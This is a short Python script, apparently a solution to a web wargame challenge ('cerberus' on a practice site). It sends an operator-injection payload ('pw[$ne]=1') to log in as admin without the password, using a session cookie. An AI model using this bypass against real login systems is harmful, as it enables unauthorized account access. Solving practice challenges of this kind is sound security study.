import requests

url = 'https://los.rubiya.kr/chall/cerberus_39f611f3642be62b883da79f092c876d.php'

res = requests.get(f'{url}?id=admin&pw[$ne]=1', cookies={'PHPSESSID': 'raf4svd9bun5g2r0sr3r9fh23v'})

if "clear" in res.text.lower():
    print("> Success")